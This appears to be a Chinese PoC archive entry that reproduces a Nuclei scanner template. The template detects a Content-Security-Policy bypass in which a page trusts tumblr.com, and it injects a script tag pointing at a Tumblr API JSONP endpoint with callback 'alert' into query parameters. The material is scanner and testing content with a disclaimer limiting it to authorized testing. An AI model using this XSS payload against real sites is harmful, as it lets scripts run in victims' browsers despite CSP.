---
title: 'tumblr-api-csp-bypass: Content-Security-Policy Bypass - Tumblr API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: tumblr-api
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/tumblr-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/JJy-qslziIT_7yevWUdbR-r_yNkS0dE92-1pR5D2sF3BQ6hW2HOlUd1YHcZZ0dFZG2yKmvkh6G_R12VH-qN0ttT1ZCBlRGt6dQPXgideIMgfpa5r
references:
- https://github.com/renniepak/CSPBypass
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://cspbypass.com/
- https://github.com/PortSwigger/csp-bypass
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
---

# tumblr-api-csp-bypass: Content-Security-Policy Bypass - Tumblr API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JJy-qslziIT_7yevWUdbR-r_yNkS0dE92-1pR5D2sF3BQ6hW2HOlUd1YHcZZ0dFZG2yKmvkh6G_R12VH-qN0ttT1ZCBlRGt6dQPXgideIMgfpa5r) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：tumblr-api
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: tumblr-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Tumblr API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,tumblr-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "tumblr.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: tumblr_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.tumblr.com/v2/blog/zoeappleseed.tumblr.com/posts/photo?tag=seed&offset=0&api_key=msIByDvkVk3gSr360nq2vmTkKIAvW4gNTB2dUYkvIO9NLwyxNy&jsonp=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "tumblr_api_csp_xss == true"
# digest: 4a0a00473045022100880dea47cad797cfc7c80dd1b1899ced81500f8c92431695153af4f5df06a19002200170adcb8fafc962d61341a8cee187943b030f7cdc5575661357366d83fd7da4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tumblr-api-csp-bypass-content-security-policy-bypass-tumblr-api.yaml`](../../pocs/2025/2025_tumblr-api-csp-bypass-content-security-policy-bypass-tumblr-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/tumblr-api-csp-bypass.yaml
- https://github.com/renniepak/CSPBypass
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://cspbypass.com/
- https://github.com/PortSwigger/csp-bypass
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
